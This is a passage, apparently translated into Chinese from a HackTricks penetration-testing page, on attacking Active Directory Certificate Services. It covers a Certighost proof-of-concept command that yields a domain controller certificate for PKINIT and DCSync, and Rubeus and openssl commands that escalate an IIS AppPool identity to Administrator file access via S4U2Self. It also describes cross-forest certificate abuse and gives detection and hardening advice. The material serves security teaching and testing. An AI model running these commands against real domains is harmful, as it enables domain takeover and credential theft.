3. 提交包含攻击者控制的 **`cdc`** 和目标 **`rmd`** 属性的证书请求。
4. 让 CA 以受控机器帐户的身份向恶意监听器进行身份验证，但在响应身份查询时提供 **目标 DC** 的属性。
5. 获取由 CA 签名的 **DC 证书**，然后将其用于 **PKINIT**。

```bash
sudo python3 certighost.py -d playground.local -u lowpriv -p 'Password1234' --dc-ip 192.168.1.10
```

PoC 的实用运行时标志：

- `--listener <ip>`：显式选择在 `cdc` 中公布的回调 IP
- `--computer-name <NAME$>`：复用现有机器帐户，而不是创建新帐户

**操作说明：**

- PoC 需要 **root** 权限，因为它要绑定到 **特权端口** `389` 和 `445`。
- 成功利用后，会在本地写入 **DC `.pfx`** 和 **Kerberos `.ccache`** 文件。
- 由于证书映射到 **域控制器帐户**，后续操作可包括 **基于证书的 Kerberos 身份验证**、**DCSync**，以及复用恢复的 **机器 NT 哈希**。<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="iis-apppool-machine-enrollment-to-same-host-administrator"></span>IIS AppPool 机器帐户注册为同一主机上的 Administrator

以 `ApplicationPoolIdentity` 身份运行的 IIS 池，会使用其主机的**计算机帐户**访问外部网络资源。因此，以 `IIS AppPool\<POOL>` 身份执行的代码在本地令牌中仍是低权限，但可以提交 AD CS 请求，由 CA 将其验证为 `HOST$`；这是出站身份转换， 并非令牌模拟，也不是 Potato 式的本地提权。<sup>[[19]](#references)[[20]](#references)</sup>

此攻击链要求 IIS 主机已加入域、Enterprise CA 可通过 RPC 访问、已发布计算机有权注册的机器身份验证模板、支持 PKINIT，并且 KDC/SMB 网络可达。自定义池身份会改变出站主体，因此在假定身份为 `HOST$` 前，请确认该池确实使用 `ApplicationPoolIdentity`。<sup>[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="attacker-controlled-key-enrollment"></span>使用攻击者控制的密钥进行注册

在 IIS 服务器之外生成密钥对和 CSR，并妥善保留私钥。从已失陷的工作进程提交**仅 CSR**。[Certi-Bhai ASPX PoC](https://github.com/incredibleindishell/Certi-Bhai/blob/main/IIS_Privilege_escalation/cert.aspx) 会实例化 `CertificateAuthority.Request`， 设置 `CertificateTemplate:Machine`，调用 `ICertRequest::Submit`，并返回签发的证书。使用 CA 配置字符串 `CAHOST\CA-NAME`；标准的 `Machine` 模板会从 AD 构建使用者，因此无需提供请求者指定的使用者/ SAN 数据。<sup>[[18]](#references)[[19]](#references)[[21]](#references)</sup>

将返回的证书与**对应的已保留密钥**配合使用。只有当 Windows 已能将证书与可访问的私钥关联时，`certutil -MergePFX machine_cert.cer machine_cert.pfx` 才能正常工作；对于分开的 PEM 文件，请显式创建 PKCS#12：<sup>[[19]](#references)[[23]](#references)</sup>

```bash
openssl pkcs12 -export -in machine_cert.cer -inkey machine_cert.key \
  -out machine_cert.pfx -name 'HOST$'
```

使用 PFX 进行 PKINIT，并将返回的计算机 TGT 保留为 base64 格式，而不要立即注入：<sup>[[5]](#references)[[19]](#references)</sup>

```powershell
Rubeus.exe asktgt /user:HOST$ /domain:DOMAIN /certificate:machine_cert.pfx `
  /password:PFX_PASSWORD /nowrap
```

### <span class="translation-source-anchor" id="s4u2self-plus-same-host-service-substitution"></span>S4U2Self 加同主机服务替换

S4U2Self 允许服务获取一张**发给自身**的票据，其中包含另一用户的授权数据。凭借计算机 TGT，Rubeus 可以为特权用户请求该票据，将返回的 KRB-CRED 中的服务名称改写为 CIFS，然后注入该票据。这是本地的“委派给自己”原语：不需要 S4U2Proxy 或 `msDS-AllowedToDelegateTo` 条目。<sup>[[5]](#references)[[17]](#references)[[22]](#references)</sup>

```powershell
Rubeus.exe s4u /self /impersonateuser:Administrator `
  /altservice:cifs/HOST.DOMAIN /ticket:BASE64_MACHINE_TGT /ptt /nowrap

klist
dir \\HOST.DOMAIN\C$
```

替换后的票据只能供**同一计算机帐户/密钥**上的服务使用（此处为 `HOST` 上的 CIFS）。它不是可在其他域计算机上重复使用的 Administrator 票据。此外，演示的结果是以 Administrator 身份获得特权 SMB/文件系统访问权限；要获取本地 `NT AUTHORITY\SYSTEM` 进程，仍需另行执行远程执行步骤。<sup>[[5]](#references)[[17]](#references)[[19]](#references)</sup>

### <span class="translation-source-anchor" id="detection-and-hardening"></span>检测与加固

- 在 CA 上，关联证书服务事件 **4886**（收到请求）和 **4887**（已颁发），以发现 IIS 服务器帐户发起的异常 `Machine` 模板请求。<sup>[[19]](#references)[[24]](#references)</sup>
- 在 DC 上，当使用证书预身份验证时，事件 **4768** 会包含证书字段；针对 Web 服务器帐户发起的异常 PKINIT TGT 请求设置警报。随后检查涉及特权冒充身份和同一主机的 **4769** 请求。由于 Rubeus 的 `/altservice` 会在客户端改写 KRB-CRED 服务名称，因此不要要求 DC 端 4769 中的服务名称为 `cifs`。<sup>[[5]](#references)[[25]](#references)[[26]](#references)</sup>
- 搜寻访问 CA RPC 端点的 `w3wp.exe`、异常创建的 ASPX 文件、经 Kerberos 身份验证的管理共享访问，以及转储机密的活动。尽可能限制应用层访问 CA RPC/KDC/SMB，并移除非业务所需的计算机注册权限或机器身份验证模板。<sup>[[19]](#references)</sup>

## <span class="translation-source-anchor" id="compromising-forests-with-certificates-explained-in-passive-voice"></span>以被动语态解释使用证书攻陷林

### <span class="translation-source-anchor" id="breaking-of-forest-trusts-by-compromised-cas"></span>被攻陷的 CA 如何破坏林信任

**跨林注册**的配置相对简单。资源林的**根 CA 证书**由管理员**发布到帐户林**，资源林的**企业 CA**证书则被**添加到每个帐户林中的 `NTAuthCertificates` 和 AIA 容器**。换言之，这种安排赋予资源林中的 **CA 对其管理 PKI 的所有其他林的完全控制权**。如果攻击者**攻陷此 CA**，他们就能**伪造资源林和帐户林中所有用户的证书**，从而破坏林的安全边界。<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="enrollment-privileges-granted-to-foreign-principals"></span>授予外部主体的注册权限

在多林环境中，对于**发布证书模板**且这些模板允许**经过身份验证的用户或外部主体**（即企业 CA 所属林之外的用户/组）拥有**注册和编辑权限**的企业 CA，必须谨慎对待。\
跨信任关系进行身份验证后，AD 会将**经过身份验证的用户 SID**添加到用户令牌中。因此，如果某个域拥有一个企业 CA，且其模板**允许经过身份验证的用户进行注册**，那么来自其他林的用户也可能**注册该模板**。同样，如果模板**明确向外部主体授予注册权限**，便会**建立跨林访问控制关系**，使一个林中的主体能够**注册另一个林中的模板**。

这两种情形都会导致从一个林到另一个林的**攻击面扩大**。攻击者可以利用证书模板的设置，在外部域中获取额外权限。<sup>[[6]](#references)</sup>


## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [aniqfakhrul/CVE-2026-54121 概念验证代码仓库](https://github.com/aniqfakhrul/CVE-2026-54121)
- [2] [H0j3n - Certighost 技术分析](https://gist.github.com/H0j3n/a5ef2609b5f2944ac2390a191a534c26)
- [3] [Certify 2.0 – SpecterOps 博客](https://specterops.io/blog/2025/08/11/certify-2-0/)
- [4] [GhostPack/Certify](https://github.com/GhostPack/Certify)
- [5] [GhostPack/Rubeus](https://github.com/GhostPack/Rubeus)
- [6] [SpecterOps – 认证预先拥有：滥用 Active Directory 证书服务](https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf)
- [7] [Oliver Lyak – Certipy 4.0：ESC9、ESC10、BloodHound 图形界面、新身份验证与请求方法等](https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-request-methods-and-more-7237d88061f7)
- [8] [SpecterOps – Shadow Credentials：滥用密钥信任账户映射来接管账户](https://specterops.io/blog/2021/06/17/shadow-credentials-abusing-key-trust-account-mapping-for-account-takeover/)
- [9] [CQure Academy – 增强型密钥（误）用法的故事](https://cqureacademy.com/blog/enhanced-key-usage)
- [10] [Compass Security – 通过 RPC 中继至 AD 证书服务](https://blog.compass-security.com/2022/11/relaying-to-ad-certificate-services-over-rpc/)
- [11] [hajo – ESC12：使用 YubiHSM 获取 ADCS CA 的 Shell 访问权限](https://pkiblog.knobloch.info/esc12-shell-access-to-adcs-ca-with-yubihsm)
- [12] [SpecterOps – ADCS ESC13 滥用技术](https://specterops.io/blog/2024/02/14/adcs-esc13-abuse-technique/)
- [13] [SpecterOps – ADCS ESC14 滥用技术](https://specterops.io/blog/2024/02/28/adcs-esc14-abuse-technique/)
- [14] [Certipy Wiki – 权限提升（ESC1-ESC17）](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation)
- [15] [TrustedSec – EKUwu：不只是又一个 AD CS ESC](https://trustedsec.com/blog/ekuwu-not-just-another-ad-cs-esc)
- [16] [Furious5 – AD CS ESC16：错误配置与利用](https://medium.com/@muneebnawaz3849/ad-cs-esc16-misconfiguration-and-exploitation-9264e022a8c6)
- [17] [Charlie Clark – 重访“Delegate 2 Thyself”](https://exploit.ph/revisiting-delegate-2-thyself.html)
- [18] [incredibleindishell/Certi-Bhai – IIS AD CS 注册概念验证代码](https://github.com/incredibleindishell/Certi-Bhai/blob/main/IIS_Privilege_escalation/cert.aspx)
- [19] [Mannu Linux – 通过 AD CS RPC 终结点从 IIS AppPool 提升权限](https://mannulinux.org/2026/08/Privilege-escalation-from-IIS-AppPool-to-NT-AuthoritySYSTEM-via-AD-CS-RPC-endpoint.html)
- [20] [Microsoft – 应用程序池标识](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities)
- [21] [微软 – ICertRequest::Submit](https://learn.microsoft.com/en-us/windows/win32/api/certcli/nf-certcli-icertrequest-submit)
- [22] [Microsoft 开放规范 – S4U2self](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/02636893-7a1f-4357-af9a-b672e3e3de13)
- [23] [OpenSSL – pkcs12 命令](https://docs.openssl.org/3.6/man1/openssl-pkcs12/)
- [24] [Microsoft – 审计认证服务](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/audit-certification-services)
- [25] [Microsoft – 事件 4768：请求了 Kerberos 身份验证票证](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4768)
- [26] [Microsoft – 事件 4769：请求了 Kerberos 服务票证](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4769)
- [27] [incredibleindishell/Certi-Bhai – AD CS PowerShell 利用工具包](https://github.com/incredibleindishell/Certi-Bhai)

{{#include ../../../banners/hacktricks-training.md}}
